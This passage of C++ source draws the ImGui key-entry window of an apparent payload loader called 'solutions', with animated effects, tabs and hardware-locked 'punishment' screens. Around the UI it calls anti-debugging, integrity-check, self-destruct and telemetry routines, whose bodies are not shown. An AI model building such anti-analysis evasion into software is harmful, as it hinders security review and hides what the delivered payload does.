                IM_COL32(255, 255, 255, hovered ? 65 : 30), ph * 0.5f);
    const float kx = px0 + 10.0f + t * (pw - 20.0f);
    dl->AddCircleFilled(ImVec2(kx, py0 + ph * 0.5f), 7.0f, IM_COL32(242, 242, 246, 255), 20);
    return clicked;
}

static bool draw_loader_int_slider(const char* label, int* v, int vmin, int vmax,
                                   const char* unit, float x, float y, float row_w) {
    const float row_h = 30.0f;
    ImGui::SetCursorPos(ImVec2(x, y));
    const ImVec2 p = ImGui::GetCursorScreenPos();
    ImDrawList* dl = ImGui::GetWindowDrawList();
    const ImVec2 lsz = ImGui::CalcTextSize(label);
    dl->AddText(ImVec2(p.x, p.y + (row_h - lsz.y) * 0.5f), IM_COL32(228, 228, 234, 255), label);

    const float tx0 = p.x + 236.0f;
    const float tx1 = p.x + row_w - 82.0f;
    const float track_w = (tx1 > tx0 + 40.0f) ? (tx1 - tx0) : 120.0f;
    ImGui::SetCursorScreenPos(ImVec2(tx0 - 8.0f, p.y));
    ImGui::InvisibleButton(label, ImVec2(track_w + 16.0f, row_h));
    bool changed = false;
    if (ImGui::IsItemActive() && vmax > vmin) {
        float frac = (ImGui::GetIO().MousePos.x - tx0) / track_w;
        if (frac < 0.0f) frac = 0.0f;
        if (frac > 1.0f) frac = 1.0f;
        int nv = vmin + (int)(frac * (float)(vmax - vmin) + 0.5f);
        nv = ((nv + 25) / 50) * 50;
        if (nv < vmin) nv = vmin;
        if (nv > vmax) nv = vmax;
        if (nv != *v) { *v = nv; changed = true; }
    }
    const float frac = (vmax > vmin) ? ((float)(*v - vmin) / (float)(vmax - vmin)) : 0.0f;
    const float cy = p.y + row_h * 0.5f;
    const float kx = tx0 + frac * track_w;
    dl->AddRectFilled(ImVec2(tx0, cy - 2.5f), ImVec2(tx0 + track_w, cy + 2.5f), IM_COL32(34, 34, 40, 255), 2.5f);
    dl->AddRectFilled(ImVec2(tx0, cy - 2.5f), ImVec2(kx, cy + 2.5f),
                      ImColor(accent_color[0], accent_color[1], accent_color[2], 0.95f), 2.5f);
    dl->AddCircleFilled(ImVec2(kx, cy), ImGui::IsItemActive() || ImGui::IsItemHovered() ? 7.0f : 6.0f,
                        IM_COL32(242, 242, 246, 255), 20);

    char vbuf[32]{};
    _snprintf_s(vbuf, sizeof(vbuf), _TRUNCATE, "%d %s", *v, unit ? unit : "");
    const ImVec2 vsz = ImGui::CalcTextSize(vbuf);
    dl->AddText(ImVec2(p.x + row_w - vsz.x, p.y + (row_h - vsz.y) * 0.5f),
                IM_COL32(190, 192, 204, 255), vbuf);
    return changed;
}

static int run_key_box_and_load(SltnUnlockedPayload* out_payload, char* out_key_tag, size_t tag_cap) {
    if (out_key_tag && tag_cap) out_key_tag[0] = 0;
    ensure_loader_locks();
    int64_t rem = 0;
    int punish_tier = sltn_tamper_strike_state(&rem);
    int64_t punish_rem = rem;
    if (punish_tier >= 2) {
        telemetry_post_status("", "", (punish_tier >= 3) ? "Check Lock" : "Check V2", NULL, 0);
        if (InterlockedExchange(&g_server_unban_clear, 0) != 0) {
            punish_tier = sltn_tamper_strike_state(&punish_rem);
        }
    }
    if (!sltn_verify_self_integrity() || sltn_debugger_detected()) {
        if (!sltn_last_tamper_reason()[0]) sltn_set_tamper_reason("Startup Integrity/Debugger");
        self_destruct_and_vanish("", "Loader UI Init", true);
        return 5;
    }
    if (punish_tier >= 2) {
        self_destruct_and_vanish("", "Locked Machine UI Gate", false);
        return 5;
    }

    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    load_loader_options();
    if (punish_tier >= 2) {
        dpapi_save_key("");
    } else {
        dpapi_load_key(g_kv.key, sizeof(g_kv.key));
    }

    const int sw = GetSystemMetrics(SM_CXSCREEN);
    const int sh = GetSystemMetrics(SM_CYSCREEN);
    const int wx = (sw > kWinW) ? (sw - kWinW) / 2 : 0;
    const int wy = (sh > kWinH) ? (sh - kWinH) / 2 : 0;

    WNDCLASSEXW wc = {
        sizeof(wc), CS_CLASSDC, WndProc, 0L, 0L,
        GetModuleHandleW(NULL), NULL,
        (HCURSOR)LoadImageW(NULL, MAKEINTRESOURCEW(32512), IMAGE_CURSOR, 0, 0, LR_SHARED),
        NULL, NULL, L"SolutionsWndClass", NULL
    };
    ::RegisterClassExW(&wc);
    HWND hwnd = ::CreateWindowExW(
        WS_EX_APPWINDOW, wc.lpszClassName, L"solutions",
        WS_POPUP, wx, wy, kWinW, kWinH, NULL, NULL, wc.hInstance, NULL);

    if (!CreateDeviceD3D(hwnd)) {
        CleanupDeviceD3D();
        ::DestroyWindow(hwnd);
        ::UnregisterClassW(wc.lpszClassName, wc.hInstance);
        CoUninitialize();
        return 1;
    }

    HRGN rgn = CreateRoundRectRgn(0, 0, kWinW + 1, kWinH + 1, 20, 20);
    if (rgn) SetWindowRgn(hwnd, rgn, TRUE);

    ::ShowWindow(hwnd, SW_SHOW);
    ::UpdateWindow(hwnd);
    ::SetForegroundWindow(hwnd);

    IMGUI_CHECKVERSION();
    ImGui::CreateContext();
    ImGuiIO& io = ImGui::GetIO();
    io.IniFilename = nullptr;

    /* Static embedded font arrays live in .rdata/.data — never let ImGui free them! */
    ImFontConfig font_cfg;
    font_cfg.FontDataOwnedByAtlas = false;
    default_segu = io.Fonts->AddFontFromMemoryTTF(&seguoe, sizeof seguoe, 18, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    segu = io.Fonts->AddFontFromMemoryTTF(&seguoe, sizeof seguoe, 36, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    bold_segu = io.Fonts->AddFontFromMemoryTTF(&bold_segue, sizeof bold_segue, 34, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    ico = io.Fonts->AddFontFromMemoryTTF(&icon, sizeof icon, 22, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    ico_combo = io.Fonts->AddFontFromMemoryTTF(&icon, sizeof icon, 18, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    ico_button = io.Fonts->AddFontFromMemoryTTF(&icon, sizeof icon, 22, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());
    ico_grande = io.Fonts->AddFontFromMemoryTTF(&icon, sizeof icon, 34, &font_cfg, io.Fonts->GetGlyphRangesCyrillic());

    trigger_preflight_async();
    int active_tab = 0;
    char hwid_copied_msg[48] = {};
    DWORD hwid_copied_at = 0;

    ImGui::StyleColorsDark();
    /* Keep the Evicted red accent across buttons and interactive focus. */
    ImVec4* cols = ImGui::GetStyle().Colors;
    cols[ImGuiCol_Button] = ImVec4(accent_color[0], accent_color[1], accent_color[2], 0.85f);
    cols[ImGuiCol_ButtonHovered] = ImVec4(accent_color[0], accent_color[1], accent_color[2], 1.00f);
    cols[ImGuiCol_ButtonActive] = ImVec4(accent_color[0] * 0.8f, accent_color[1] * 0.8f, accent_color[2] * 0.8f, 1.00f);
    cols[ImGuiCol_FrameBg] = ImVec4(0.08f, 0.08f, 0.10f, 1.00f);
    cols[ImGuiCol_FrameBgHovered] = ImVec4(0.12f, 0.12f, 0.15f, 1.00f);
    cols[ImGuiCol_FrameBgActive] = ImVec4(0.12f, 0.09f, 0.10f, 1.00f);
    cols[ImGuiCol_Text] = ImVec4(0.95f, 0.95f, 0.97f, 1.00f);
    cols[ImGuiCol_TextDisabled] = ImVec4(0.45f, 0.45f, 0.50f, 1.00f);
    cols[ImGuiCol_Border] = ImVec4(accent_color[0], accent_color[1], accent_color[2], 0.50f);
    ImGui::GetStyle().FrameBorderSize = 1.0f;
    ImGui::GetStyle().FrameRounding = 6.0f;
    ImGui::GetStyle().FramePadding = ImVec2(8.0f, 5.0f);

    ImGui_ImplWin32_Init(hwnd);
    ImGui_ImplDX9_Init(g_pd3dDevice);

    g_scene = load_texture_from_png_memory(g_pd3dDevice, background, sizeof(background));

    bool dragging = false;
    POINT drag_cursor_start{};
    RECT drag_win_start{};
    bool focused_once = false;
    bool unlocked_ready = false;
    bool done = false;
    float input_focus_anim = 0.0f;
    DWORD last_live_guard_tick = GetTickCount();
    DWORD last_rem_sync_tick = last_live_guard_tick;
    char punish_note[128] = {};
    DWORD punish_note_at = 0;

    while (!done) {
        MSG msg;
        while (::PeekMessageW(&msg, NULL, 0U, 0U, PM_REMOVE)) {
            ::TranslateMessage(&msg);
            ::DispatchMessage(&msg);
            if (msg.message == WM_QUIT) done = true;
        }
        if (done) break;

        const DWORD now_tick = GetTickCount();
        if (punish_note_at && now_tick - punish_note_at > 4000u) {
            punish_note[0] = 0;
            punish_note_at = 0;
        }
        if (now_tick - last_rem_sync_tick >= 1000u) {
            last_rem_sync_tick = now_tick;
            if (punish_tier >= 2) {
                int64_t r2 = 0;
                const int st2 = sltn_tamper_strike_state(&r2);
                if (st2 >= 3) {
                    punish_tier = 3;
                    punish_rem = 0;
                } else if (st2 == 2) {
                    punish_tier = 2;
                    punish_rem = r2;
                } else if (punish_tier == 2) {
                    punish_tier = 0;
                    punish_rem = 0;
                    _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "Cooldown expired - access restored");
                    punish_note_at = now_tick;
                }
            }
        }
        const DWORD guard_interval = 1200u;
        if (now_tick - last_live_guard_tick >= guard_interval) {
            last_live_guard_tick = now_tick;
            if (!sltn_verify_self_integrity() || sltn_debugger_detected()) {
                self_destruct_and_vanish(g_kv.key_tag, "Key UI RE Guard", true);
                break;
            }
        }

        EnterCriticalSection(&g_kv.cs);
        if (g_kv.pending_punish_tier > punish_tier) {
            punish_tier = g_kv.pending_punish_tier;
            punish_rem = g_kv.pending_punish_rem;
            active_tab = 0;
        }
        g_kv.pending_punish_tier = 0;
        const bool checking = g_kv.checking;
        const bool ok = g_kv.ok && (punish_tier == 0);
        const bool has_err = g_kv.has_error;
        char status_msg[128];
        char err_msg[128];
        snprintf(status_msg, sizeof(status_msg), "%s", g_kv.status_msg);
        snprintf(err_msg, sizeof(err_msg), "%s", g_kv.error_msg);
        LeaveCriticalSection(&g_kv.cs);

        if (ok && (!sltn_verify_self_integrity() || sltn_debugger_detected())) {
            self_destruct_and_vanish(g_kv.key_tag, "Pre-Launch RE Gate", true);
            break;
        }

        if (ok) {
            unlocked_ready = true;
            done = true;
            break;
        }

        const DWORD window_flags =
            ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize |
            ImGuiWindowFlags_NoSavedSettings | ImGuiWindowFlags_NoCollapse |
            ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoScrollWithMouse |
            ImGuiWindowFlags_NoBackground | ImGuiWindowFlags_NoMove;

        ImGui_ImplDX9_NewFrame();
        ImGui_ImplWin32_NewFrame();
        ImGui::NewFrame();

        ImGui::SetNextWindowPos(ImVec2(0.0f, 0.0f));
        ImGui::SetNextWindowSize(ImVec2((float)kWinW, (float)kWinH));
        bool menu_open = true;
        ImGui::Begin("solutions", &menu_open, window_flags);
        {
            const auto& p = ImGui::GetWindowPos();
            const auto& pWindowDrawList = ImGui::GetWindowDrawList();
            const auto& pBackgroundDrawList = ImGui::GetBackgroundDrawList();

            if (g_scene) {
                pBackgroundDrawList->AddImage(
                    (ImTextureID)g_scene,
                    ImVec2(0.0f, 0.0f), ImVec2((float)kWinW, (float)kWinH),
                    ImVec2(0.0f, 0.0f), ImVec2(1.0f, 1.0f),
                    ImColor(color_edit4[0], color_edit4[1], color_edit4[2], color_edit4[3]));
            }
            pBackgroundDrawList->AddRectFilled(
                ImVec2(p.x, p.y), ImVec2(kWinW + p.x, kWinH + p.y),
                ImColor(9, 9, 12, 208), 10.0f);

            DrawBackgroundBlur(pWindowDrawList, g_pd3dDevice);

            /* ---- Animated Background & Interactive Mouse FX ---- */
            {
                struct BgParticle { float x, y, vx, vy, r, phase; };
                struct MouseSpark { float x, y, vx, vy, life, max_life, size; bool active; };
                struct ClickRipple { float x, y, age, max_age; bool active; };
                static BgParticle pts[36];
                static MouseSpark sparks[64];
                static ClickRipple ripples[6];
                static int spark_head = 0, ripple_head = 0;
                static bool fx_init = false;
                static float fx_time = 0.0f;
                static float s_mx = (float)kWinW * 0.5f, s_my = (float)kWinH * 0.5f;
                static float prev_mx = (float)kWinW * 0.5f, prev_my = (float)kWinH * 0.5f;
                static float hover_alpha = 0.0f;
                static float spawn_accum = 0.0f;

                const float dt = (io.DeltaTime > 0.0f && io.DeltaTime < 0.1f) ? io.DeltaTime : (1.0f / 60.0f);
                fx_time += dt;

                if (!fx_init) {
                    fx_init = true;
                    unsigned seed = 0x517CC1B7u;
                    auto rndf = [&]() -> float {
                        seed = seed * 1664525u + 1013904223u;
                        return (float)((seed >> 8) & 0xFFFFu) / 65535.0f;
                    };
                    for (int i = 0; i < (int)_countof(pts); ++i) {
                        pts[i].x = rndf() * (float)kWinW;
                        pts[i].y = rndf() * (float)kWinH;
                        const float ang = rndf() * 6.2831853f;
                        const float spd = 10.0f + rndf() * 20.0f;
                        pts[i].vx = cosf(ang) * spd;
                        pts[i].vy = sinf(ang) * spd;
                        pts[i].r = 1.2f + rndf() * 1.6f;
                        pts[i].phase = rndf() * 6.2831853f;
                    }
                }

                const ImVec2 raw_mp = ImGui::GetMousePos();
                const bool mp_valid = ImGui::IsMousePosValid(&raw_mp) &&
                                      raw_mp.x >= p.x && raw_mp.x <= p.x + (float)kWinW &&
                                      raw_mp.y >= p.y && raw_mp.y <= p.y + (float)kWinH;
                const float target_hover = mp_valid ? 1.0f : 0.0f;
                hover_alpha += (target_hover - hover_alpha) * fminf(1.0f, dt * 8.0f);
                if (mp_valid) {
                    const float lx = raw_mp.x - p.x;
                    const float ly = raw_mp.y - p.y;
                    s_mx += (lx - s_mx) * fminf(1.0f, dt * 22.0f);
                    s_my += (ly - s_my) * fminf(1.0f, dt * 22.0f);
                    const float mdx = lx - prev_mx;
                    const float mdy = ly - prev_my;
                    const float mdist = sqrtf(mdx * mdx + mdy * mdy);
                    if (mdist > 2.0f) {
                        spawn_accum += mdist * 0.22f;
                        int to_spawn = (int)spawn_accum;
                        if (to_spawn > 4) to_spawn = 4;
                        spawn_accum -= (float)to_spawn;
                        static unsigned s_seed = 0x9E3779B9u;
                        for (int k = 0; k < to_spawn; ++k) {
                            s_seed = s_seed * 1664525u + 1013904223u;
                            const float u0 = (float)((s_seed >> 8) & 0xFFFFu) / 65535.0f;
                            s_seed = s_seed * 1664525u + 1013904223u;
                            const float u1 = (float)((s_seed >> 8) & 0xFFFFu) / 65535.0f;
                            MouseSpark& sp = sparks[spark_head++ % (int)_countof(sparks)];
                            sp.active = true;
                            sp.x = lx + (u0 - 0.5f) * 6.0f;
                            sp.y = ly + (u1 - 0.5f) * 6.0f;
                            sp.vx = mdx * 1.4f + (u0 - 0.5f) * 34.0f;
                            sp.vy = mdy * 1.4f + (u1 - 0.5f) * 34.0f - 8.0f;
                            sp.max_life = 0.35f + u0 * 0.35f;
                            sp.life = sp.max_life;
                            sp.size = 1.4f + u1 * 1.8f;
                        }
                    }
                    prev_mx = lx;
                    prev_my = ly;
                    if (ImGui::IsMouseClicked(0)) {
                        ClickRipple& rp = ripples[ripple_head++ % (int)_countof(ripples)];
                        rp.active = true;
                        rp.x = lx;
                        rp.y = ly;
                        rp.age = 0.0f;
                        rp.max_age = 0.55f;
                    }
                }

                const int ar = (int)(accent_color[0] * 255.0f);
                const int ag = (int)(accent_color[1] * 255.0f);
                const int ab = (int)(accent_color[2] * 255.0f);

                /* Subtle perspective grid + breathing crimson ambient orbs. */
                for (float gx = 32.0f; gx < (float)kWinW; gx += 40.0f) {
                    pBackgroundDrawList->AddLine(
                        ImVec2(p.x + gx, p.y), ImVec2(p.x + gx, p.y + (float)kWinH),
                        IM_COL32(255, 255, 255, 7), 1.0f);
                }
                for (float gy = 32.0f; gy < (float)kWinH; gy += 40.0f) {
                    pBackgroundDrawList->AddLine(
                        ImVec2(p.x, p.y + gy), ImVec2(p.x + (float)kWinW, p.y + gy),
                        IM_COL32(255, 255, 255, 7), 1.0f);
                }
                for (int b = 0; b < 3; ++b) {
                    const float bx = (float)kWinW * (0.22f + 0.28f * (float)b) + cosf(fx_time * (0.35f + 0.11f * b) + b * 2.1f) * 90.0f;
                    const float by = (float)kWinH * (0.35f + 0.18f * (b & 1)) + sinf(fx_time * (0.29f + 0.09f * b) + b * 1.3f) * 55.0f;
                    const float base_rad = 110.0f + 22.0f * (float)b;
                    for (int ring = 4; ring >= 1; --ring) {
                        const float rr = base_rad * ((float)ring / 4.0f);
                        const int ra = 6 + (5 - ring) * 3;
                        pBackgroundDrawList->AddCircleFilled(
                            ImVec2(p.x + bx, p.y + by), rr, IM_COL32(ar, ag, ab, ra), 32);
                    }
                }

                /* Interactive cursor ambient spotlight in background. */
                if (hover_alpha > 0.02f) {
                    for (int ring = 5; ring >= 1; --ring) {
                        const float rr = 140.0f * ((float)ring / 5.0f);
                        const int ra = (int)((4.0f + (6 - ring) * 3.5f) * hover_alpha);
                        pBackgroundDrawList->AddCircleFilled(
                            ImVec2(p.x + s_mx, p.y + s_my), rr, IM_COL32(ar, ag, ab, ra), 36);
                    }
                }

                /* Drifting particle constellation with mouse tether & gentle drift attraction. */
                for (int i = 0; i < (int)_countof(pts); ++i) {
                    BgParticle& pt = pts[i];
                    if (hover_alpha > 0.05f) {
                        const float dx = s_mx - pt.x;
                        const float dy = s_my - pt.y;
                        const float d2 = dx * dx + dy * dy;
                        if (d2 > 225.0f && d2 < 21000.0f) {
                            const float d = sqrtf(d2);
                            const float pull = (1.0f - d / 145.0f) * 26.0f * hover_alpha * dt;
                            pt.x += (dx / d) * pull;
                            pt.y += (dy / d) * pull;
                        }
                    }
                    pt.x += pt.vx * dt;
                    pt.y += pt.vy * dt;
                    if (pt.x < -8.0f) pt.x += (float)kWinW + 16.0f;
                    else if (pt.x > (float)kWinW + 8.0f) pt.x -= (float)kWinW + 16.0f;
                    if (pt.y < -8.0f) pt.y += (float)kWinH + 16.0f;
                    else if (pt.y > (float)kWinH + 8.0f) pt.y -= (float)kWinH + 16.0f;
                }
                for (int i = 0; i < (int)_countof(pts); ++i) {
                    for (int j = i + 1; j < (int)_countof(pts); ++j) {
                        const float dx = pts[j].x - pts[i].x;
                        const float dy = pts[j].y - pts[i].y;
                        const float d2 = dx * dx + dy * dy;
                        if (d2 < 8836.0f) {
                            const float t = 1.0f - sqrtf(d2) / 94.0f;
                            const int la = (int)(t * t * 52.0f);
                            pBackgroundDrawList->AddLine(
                                ImVec2(p.x + pts[i].x, p.y + pts[i].y),
                                ImVec2(p.x + pts[j].x, p.y + pts[j].y),
                                IM_COL32(215, 70, 75, la), 1.0f);
                        }
                    }
                    if (hover_alpha > 0.02f) {
                        const float dx = s_mx - pts[i].x;
                        const float dy = s_my - pts[i].y;
                        const float d2 = dx * dx + dy * dy;
                        if (d2 < 17689.0f) {
                            const float t = 1.0f - sqrtf(d2) / 133.0f;
                            const int ma = (int)(t * t * 130.0f * hover_alpha);
                            pBackgroundDrawList->AddLine(
                                ImVec2(p.x + pts[i].x, p.y + pts[i].y),
                                ImVec2(p.x + s_mx, p.y + s_my),
                                IM_COL32(ar, ag + 40, ab + 45, ma), 1.0f);
                        }
                    }
                    const float pulse = 0.65f + 0.35f * sinf(fx_time * 2.2f + pts[i].phase);
                    const int pa = (int)(85.0f * pulse);
                    pBackgroundDrawList->AddCircleFilled(
                        ImVec2(p.x + pts[i].x, p.y + pts[i].y), pts[i].r,
                        IM_COL32(235, 195, 198, pa), 12);
                }

                /* Mouse trail sparks & click ripples rendered cleanly above card chrome. */
                ImDrawList* pFgDrawList = ImGui::GetForegroundDrawList();
                for (int i = 0; i < (int)_countof(sparks); ++i) {
                    MouseSpark& sp = sparks[i];
                    if (!sp.active) continue;
                    sp.life -= dt;
                    if (sp.life <= 0.0f) { sp.active = false; continue; }
                    sp.vx *= (1.0f - fminf(0.5f, dt * 3.5f));
                    sp.vy = sp.vy * (1.0f - fminf(0.5f, dt * 3.5f)) + 26.0f * dt;
                    sp.x += sp.vx * dt;
                    sp.y += sp.vy * dt;
                    const float t = sp.life / sp.max_life;
                    const int sa = (int)(t * t * 175.0f);
                    pFgDrawList->AddCircleFilled(
                        ImVec2(p.x + sp.x, p.y + sp.y), sp.size * (0.4f + 0.6f * t),
                        IM_COL32(255, (int)(85 + 135 * t), (int)(85 + 135 * t), sa), 10);
                }
                for (int i = 0; i < (int)_countof(ripples); ++i) {
                    ClickRipple& rp = ripples[i];
                    if (!rp.active) continue;
                    rp.age += dt;
                    if (rp.age >= rp.max_age) { rp.active = false; continue; }
                    const float u = rp.age / rp.max_age;
                    const float eased = 1.0f - (1.0f - u) * (1.0f - u);
                    const float rad = 6.0f + eased * 84.0f;
                    const int ra = (int)((1.0f - u) * (1.0f - u) * 135.0f);
                    pFgDrawList->AddCircle(
                        ImVec2(p.x + rp.x, p.y + rp.y), rad, IM_COL32(ar, ag + 30, ab + 30, ra), 36, 1.3f);
                }
            }

            /* Top bar divider line. */
            pWindowDrawList->AddRectFilled(
                ImVec2(18.0f + p.x, 72.0f + p.y), ImVec2(kWinW - 18.0f + p.x, 73.0f + p.y),
                ImColor(25, 25, 25, 190), 10.0f);

            /* Top-left white logo + white "solutions" + red underline accent. */
            pWindowDrawList->AddText(ico_grande, 34.f, ImVec2(22.0f + p.x, 20.0f + p.y),
                                     ImColor(255, 255, 255, 255), "U");
            pWindowDrawList->AddText(bold_segu, 32.f, ImVec2(66.0f + p.x, 18.0f + p.y),
                                     ImColor(255, 255, 255, 255), "solutions");
            pWindowDrawList->AddRectFilled(
                ImVec2(66.0f + p.x, 52.0f + p.y), ImVec2(204.0f + p.x, 54.0f + p.y),
                ImColor(accent_color[0], accent_color[1], accent_color[2], 0.95f), 4.0f);

            /* Top navigation tabs: Access | Preflight | Options */
            if (punish_tier < 2) {
                static const char* kTabNames[3] = { "Access", "Preflight", "Options" };
                for (int ti = 0; ti < 3; ++ti) {
                    const float tx = 222.0f + ti * 104.0f;
                    ImGui::SetCursorPos(ImVec2(tx, 21.0f));
                    ImGui::PushStyleColor(ImGuiCol_Button,
                        active_tab == ti ? ImVec4(accent_color[0], accent_color[1], accent_color[2], 0.90f)
                                         : ImVec4(0.11f, 0.11f, 0.14f, 0.85f));
                    if (ImGui::Button(kTabNames[ti], ImVec2(96.0f, 30.0f))) {
                        active_tab = ti;
                        if (ti == 1) trigger_preflight_async();
                    }
                    ImGui::PopStyleColor();
                }
            } else {
                active_tab = 0;
            }

            /* Top-right Minimize / Close controls. */
            ImGui::SetCursorPos(ImVec2(kWinW - 92.0f, 21.0f));
            if (ImGui::OptButton("L", ImVec2(30, 30), false)) {
                ShowWindow(hwnd, SW_MINIMIZE);
            }
            ImGui::SameLine(kWinW - 52.0f);
            if (ImGui::OptButton("B", ImVec2(30, 30), true)) {
                done = true;
            }

            /* Drag handle along the top bar. */
            if (!dragging && ImGui::IsMouseClicked(0) && !ImGui::IsAnyItemHovered()) {
                ImVec2 mp = ImGui::GetMousePos();
                if (mp.y < 72.0f && mp.x < kWinW - 105.0f) {
                    dragging = true;
                    GetCursorPos(&drag_cursor_start);
                    GetWindowRect(hwnd, &drag_win_start);
                }
            }
            if (dragging) {
                if (ImGui::IsMouseDown(0)) {
                    POINT cur{};
                    GetCursorPos(&cur);
                    SetWindowPos(hwnd, NULL,
                                 drag_win_start.left + (cur.x - drag_cursor_start.x),
                                 drag_win_start.top + (cur.y - drag_cursor_start.y),
                                 0, 0, SWP_NOSIZE | SWP_NOZORDER | SWP_NOACTIVATE);
                } else {
                    dragging = false;
                }
            }

            /* Centered main glass card inside loader window (translucent so FX breathe through). */
            const float card_w = 576.0f;
            const float card_h = 286.0f;
            const float card_x = ((float)kWinW - card_w) * 0.5f;
            const float card_y = 73.0f + (((float)kWinH - 73.0f) - card_h) * 0.5f;
            pWindowDrawList->AddRectFilled(
                ImVec2(p.x + card_x, p.y + card_y),
                ImVec2(p.x + card_x + card_w, p.y + card_y + card_h),
                IM_COL32(14, 14, 18, 206), 8.0f);
            pWindowDrawList->AddRectFilledMultiColor(
                ImVec2(p.x + card_x + 12.0f, p.y + card_y + 1.0f),
                ImVec2(p.x + card_x + card_w - 12.0f, p.y + card_y + 3.0f),
                IM_COL32(190, 38, 38, 0), IM_COL32(190, 38, 38, 120),
                IM_COL32(190, 38, 38, 0), IM_COL32(190, 38, 38, 0));
            const ImColor card_border =
                (punish_tier >= 3) ? ImColor(0.95f, 0.16f, 0.16f, 0.90f) :
                (punish_tier == 2) ? ImColor(0.96f, 0.45f, 0.14f, 0.85f) :
                (punish_tier == 1) ? ImColor(0.95f, 0.72f, 0.22f, 0.75f) :
                ImColor(accent_color[0], accent_color[1], accent_color[2], 0.38f);
            pWindowDrawList->AddRect(
                ImVec2(p.x + card_x, p.y + card_y),
                ImVec2(p.x + card_x + card_w, p.y + card_y + card_h),
                card_border,
                8.0f, 0, (punish_tier >= 1) ? 1.5f : 1.0f);

            PreflightState pf_snap{};
            ensure_loader_locks();
    EnterCriticalSection(&g_pf_cs);
            pf_snap = g_pf;
            LeaveCriticalSection(&g_pf_cs);
            if (hwid_copied_at && GetTickCount() - hwid_copied_at > 2000u) hwid_copied_msg[0] = 0;

            const float inner_w = 528.0f;
            const float inner_x = ((float)kWinW - inner_w) * 0.5f;

            if (punish_tier >= 3) {
                char v3_title[96]{};
                _snprintf_s(v3_title, sizeof(v3_title), _TRUNCATE, "%s", SLTN_STR("PUNISHMENT V3  -  ACCESS REVOKED"));
                const ImVec2 tsz = ImGui::CalcTextSize(v3_title);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - tsz.x) * 0.5f, card_y + 28.0f));
                ImGui::TextColored(ImVec4(0.98f, 0.24f, 0.24f, 1.0f), "%s", v3_title);

                char v3_sub[96]{};
                _snprintf_s(v3_sub, sizeof(v3_sub), _TRUNCATE, "%s", SLTN_STR("Repeated reverse engineering detected. Hardware locked."));
                const ImVec2 ssz = ImGui::CalcTextSize(v3_sub);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - ssz.x) * 0.5f, card_y + 66.0f));
                ImGui::TextColored(ImVec4(0.90f, 0.86f, 0.86f, 1.0f), "%s", v3_sub);

                char v3_det[96]{};
                _snprintf_s(v3_det, sizeof(v3_det), _TRUNCATE, "%s", SLTN_STR("DPAPI Key Purged  |  Session Ended  |  Hardware Revoked"));
                const ImVec2 dsz = ImGui::CalcTextSize(v3_det);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - dsz.x) * 0.5f, card_y + 98.0f));
                ImGui::TextColored(ImVec4(0.70f, 0.58f, 0.58f, 1.0f), "%s", v3_det);

                if (pf_snap.hwid_full[0]) {
                    char hw_line[64]{};
                    _snprintf_s(hw_line, sizeof(hw_line), _TRUNCATE, SLTN_STR("ID: %.28s..."), pf_snap.hwid_full);
                    const ImVec2 hsz = ImGui::CalcTextSize(hw_line);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - hsz.x) * 0.5f, card_y + 128.0f));
                    ImGui::TextColored(ImVec4(0.60f, 0.60f, 0.66f, 1.0f), "%s", hw_line);
                }

                const float b3_w = 170.0f;
                const float b3_gap = 9.0f;
                const float b3_y = card_y + 166.0f;
                ImGui::SetCursorPos(ImVec2(inner_x, b3_y));
                if (ImGui::Button("Recheck Access", ImVec2(b3_w, 38.0f))) {
                    char deny[96]{};
                    const bool ok_srv = telemetry_post_status("", "", SLTN_STR("Check Lock"), deny, sizeof(deny));
                    if (ok_srv && InterlockedExchange(&g_server_unban_clear, 0) != 0) {
                        punish_tier = sltn_tamper_strike_state(&punish_rem);
                        _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "Access restored");
                    } else {
                        EnterCriticalSection(&g_pf_cs);
                        const bool srv_up = g_pf.server_online;
                        LeaveCriticalSection(&g_pf_cs);
                        _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "%s",
                                    deny[0] ? deny : (srv_up ? SLTN_STR("Device lock active - contact admin")
                                                             : "Server offline or unreachable"));
                    }
                    punish_note_at = GetTickCount();
                }
                ImGui::SetCursorPos(ImVec2(inner_x + b3_w + b3_gap, b3_y));
                if (ImGui::Button(SLTN_STR("Copy ID"), ImVec2(b3_w, 38.0f)) && pf_snap.hwid_full[0]) {
                    copy_text_to_clipboard(hwnd, pf_snap.hwid_full);
                    _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "%s", SLTN_STR("ID copied to clipboard"));
                    punish_note_at = GetTickCount();
                }
                ImGui::SetCursorPos(ImVec2(inner_x + (b3_w + b3_gap) * 2.0f, b3_y));
                if (ImGui::Button("Exit", ImVec2(inner_w - (b3_w + b3_gap) * 2.0f, 38.0f))) {
                    done = true;
                }

                if (punish_note[0]) {
                    const ImVec2 nsz = ImGui::CalcTextSize(punish_note);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - nsz.x) * 0.5f, card_y + 226.0f));
                    ImGui::TextColored(ImVec4(0.95f, 0.72f, 0.35f, 1.0f), "%s", punish_note);
                }
            } else if (punish_tier == 2) {
                char v2_title[96]{};
                _snprintf_s(v2_title, sizeof(v2_title), _TRUNCATE, "%s", SLTN_STR("PUNISHMENT V2  -  COOLDOWN ACTIVE"));
                const ImVec2 tsz = ImGui::CalcTextSize(v2_title);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - tsz.x) * 0.5f, card_y + 24.0f));
                ImGui::TextColored(ImVec4(0.98f, 0.50f, 0.18f, 1.0f), "%s", v2_title);

                char timer_buf[64]{};
                const long long mins = (punish_rem > 0) ? (punish_rem / 60) : 0;
                const long long secs = (punish_rem > 0) ? (punish_rem % 60) : 0;
                _snprintf_s(timer_buf, sizeof(timer_buf), _TRUNCATE, "Cooldown Remaining: %02lld:%02lld", mins, secs);
                const ImVec2 tmsz = ImGui::CalcTextSize(timer_buf);
